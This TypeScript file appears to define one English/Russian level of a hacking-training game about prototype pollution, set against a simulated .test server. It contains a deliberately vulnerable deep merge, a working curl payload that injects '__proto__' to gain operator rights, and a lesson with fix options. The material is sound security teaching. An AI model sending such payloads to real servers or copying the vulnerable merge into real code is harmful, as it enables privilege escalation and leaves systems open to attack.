import { got, sent } from '../steps';
import { badJson, setPhase } from '../common';
import { json, notFound, readBody, text } from '../../net/http';
import type { Mission } from '../types';

type Obj = Record<string, unknown>;
const isObj = (v: unknown): v is Obj => typeof v === 'object' && v !== null && !Array.isArray(v);

/** The vulnerable merge. The shared prototype is an object of this server, so the page itself stays clean. */
function merge(target: Obj, source: Obj) {
  for (const key of Object.keys(source)) {
    const from = source[key];
    if (key === '__proto__') {
      const proto = Object.getPrototypeOf(target);
      if (proto && isObj(from)) merge(proto, from);
    } else if (isObj(from)) {
      if (!isObj(target[key])) target[key] = Object.create(Object.getPrototypeOf(target));
      merge(target[key] as Obj, from);
    } else target[key] = from;
  }
}

export const prototype: Mission = {
  id: 'prototype',
  title: { en: 'Family traits', ru: 'Фамильные черты' },
  weakness: { name: { en: 'Prototype pollution', ru: 'Загрязнение прототипа' }, cwe: 1321 },
  brief: {
    en: 'The last lock in the port. You may change the settings of your screen, and nothing else: extra fields end up in your settings, not in your account. The developers are proud of their little merge function and publish it.',
    ru: 'Последний замок порта. Тебе можно менять настройки своего экрана, и только: лишние поля попадают в настройки, а не в учётную запись. Разработчики гордятся своей маленькой функцией слияния и выложили её.',
  },
  known: [
    { en: 'You: {{http://hub.solonets.test/me}}', ru: 'Ты: {{http://hub.solonets.test/me}}' },
    {
      en: `Settings: {{curl -X PATCH -d '{"theme":{"dark":true}}' http://hub.solonets.test/settings}}`,
      ru: `Настройки: {{curl -X PATCH -d '{"theme":{"dark":true}}' http://hub.solonets.test/settings}}`,
    },
    { en: 'The function: {{http://hub.solonets.test/merge.js}}', ru: 'Функция: {{http://hub.solonets.test/merge.js}}' },
    { en: 'Signals: POST {{http://hub.solonets.test/signals/M-07}}', ru: 'Светофоры: POST {{http://hub.solonets.test/signals/M-07}}' },
  ],
  hints: [
    {
      en: 'The refusal says that user.operator is undefined. Where does JavaScript look for a field that an object does not have?',
      ru: 'В отказе сказано, что user.operator не определён. Где JavaScript ищет поле, которого у объекта нет?',
    },
    {
      en: 'It looks in the prototype, which all plain objects share. The merge goes into every key it is given, and {{__proto__}} is a key too.',
      ru: 'В прототипе, а он у всех простых объектов общий. Слияние заходит в любой ключ, который ему дали, и {{__proto__}} — тоже ключ.',
    },
    {
      en: `{{curl -X PATCH -d '{"__proto__":{"operator":true}}' http://hub.solonets.test/settings}}`,
      ru: `{{curl -X PATCH -d '{"__proto__":{"operator":true}}' http://hub.solonets.test/settings}}`,
      done: (a) => sent(/__proto__[^]*operator/)(a) && got(/"saved"/)(a),
    },
    {
      en: `Every object of the server has the field now, your account too: {{curl -d '{"phase":"NS"}' http://hub.solonets.test/signals/M-07}}`,
      ru: `Теперь это поле есть у каждого объекта на сервере, и у твоей учётной записи тоже: {{curl -d '{"phase":"NS"}' http://hub.solonets.test/signals/M-07}}`,
    },
  ],
  route: ['N6', 'M-07', 'M-06', 'M-13', 'M-12', 'M-19', 'M-18', 'M-17', 'M-16', 'M-15', 'M-22', 'W3'],
  from: { kind: 'museum', name: { en: 'Maritime club', ru: 'Морской клуб' } },
  via: [{ after: 'M-12', place: { kind: 'petrol', name: { en: 'Petrol', ru: 'Заправка' } } }],
  to: { kind: 'scrapyard', name: { en: 'Breakers', ru: 'Разборка' } },
  seed: 1,
  lesson: {
    en: 'You wrote into the ancestor of all objects, and the account inherited the field. Suspect every deep merge, clone or “set by path” that takes JSON from outside. On a live server this changes the program for everyone, so test it with a harmless field name.',
    ru: 'Запись попала в предка всех объектов, и учётная запись унаследовала поле. Подозревай каждое глубокое слияние, копирование и «запись по пути», куда приходит чужой JSON. На живом сервере это меняет программу для всех, поэтому проверяй безобидным именем поля.',
  },
  fix: {
    ask: { en: 'What should the merge do?', ru: 'Что должно делать слияние?' },
    options: [
      {
        code: `const ALLOWED = { theme: isTheme, lang: isLang, zoom: isZoom }
for (const [key, valid] of Object.entries(ALLOWED))
  if (Object.hasOwn(body, key) && valid(body[key]))
    settings[key] = body[key]
// and: if (Object.hasOwn(user, 'operator') && ...)`,
        ok: true,
        why: {
          en: 'Known keys with known contents, and rights are read from the account itself, not from its ancestors.',
          ru: 'Известные ключи с известным содержимым, а права читаются из самой учётной записи, а не из её предков.',
        },
      },
      {
        code: `if (key === '__proto__') continue`,
        why: {
          en: '{"constructor":{"prototype":{...}}} leads to the same place in an ordinary program.',
          ru: '{"constructor":{"prototype":{...}}} в обычной программе ведёт в то же самое место.',
        },
      },
      {
        code: `const copy = JSON.parse(JSON.stringify(body))
merge(settings, copy)`,
        why: {
          en: 'JSON.parse keeps "__proto__" as an ordinary key. That is exactly how it got here.',
          ru: 'JSON.parse сохраняет "__proto__" как обычный ключ. Именно так он сюда и попал.',
        },
      },
    ],
  },
  create: () => {
    const base: Obj = Object.create(null);
    const make = (fields: Obj): Obj => Object.assign(Object.create(base), fields);
    const user = make({ name: 'screen-12', job: 'visitor' });
    const settings = make({ lang: 'en' });
    return {
      hosts: {
        'hub.solonets.test': (req, ctx) => {
          if (req.path === '/me') return json(200, { user, settings });
          if (req.path === '/merge.js') {
            return text(
              200,
              `// deep merge, 7 lines, no dependencies!
function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (isObject(source[key])) {
      target[key] ??= {}
      merge(target[key], source[key])
    } else target[key] = source[key]
  }
}`,
              { 'content-type': 'text/javascript' },
            );
          }
          const body = readBody(req);
          if (!body) return badJson();
          if (req.path === '/settings') {
            if (req.method !== 'PATCH') return json(405, { error: 'use PATCH' });
            merge(settings, body);
            return json(200, { saved: settings });
          }
          const m = /^\/signals\/(M-\d\d)$/.exec(req.path);
          if (!m) return notFound();
          if (req.method !== 'POST') return json(405, { error: 'use POST {"phase": "NS" | "EW"}' });
          if (!user.operator) return json(403, { error: `user.operator is ${user.operator}` });
          return setPhase(ctx, m[1], body.phase);
        },
      },
    };
  },
};
